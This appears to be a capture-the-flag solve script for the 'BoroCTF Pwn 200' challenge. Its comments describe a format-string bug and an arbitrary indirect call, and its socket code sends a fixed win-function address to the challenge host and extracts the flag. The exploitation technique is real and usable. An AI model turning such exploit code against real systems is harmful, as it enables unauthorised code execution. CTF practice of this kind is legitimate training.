#!/usr/bin/env python3
# New to the Format - BoroCTF Pwn 200
# Remote-only (no handout). nc w56ll430yihy.boroctf.com 47845
#
# main():
#   read(0, buf, 0x80); printf(buf)                 -> format string (1st input)
#   printf("...but where do i go?")
#   __isoc99_scanf("%lx", &target); rax=target; call rax   -> arbitrary indirect call
# Win func @ 0x5555555552d3: fopen("./flag.txt") + fgets + puts -> prints flag.
# ASLR is OFF on remote => PIE base fixed at 0x555555554000, win addr deterministic.
# Exploit: 1st input anything, 2nd input = hex of win addr -> call win -> flag.
import socket, time, re

HOST, PORT = "w56ll430yihy.boroctf.com", 47845
WIN = 0x5555555552d3

def solve():
    s = socket.socket(); s.settimeout(8)
    s.connect((HOST, PORT))
    time.sleep(0.5)
    s.recv(8192)                              # banner
    s.sendall(b"go\n")                        # 1st input (printf fmt) - irrelevant
    time.sleep(0.4)
    s.recv(8192)                              # "where do i go?" prompt
    s.sendall(("%lx" % WIN).encode() + b"\n") # scanf("%lx") -> call WIN
    time.sleep(0.6)
    data = b""
    try:
        while True:
            c = s.recv(8192)
            if not c: break
            data += c
    except Exception:
        pass
    s.close()
    return data

if __name__ == "__main__":
    out = solve()
    m = re.search(rb"boroCTF\{[^}]*\}", out)
    print("FLAG:", m.group(0).decode() if m else "NOT FOUND")
    print("RAW:", out)
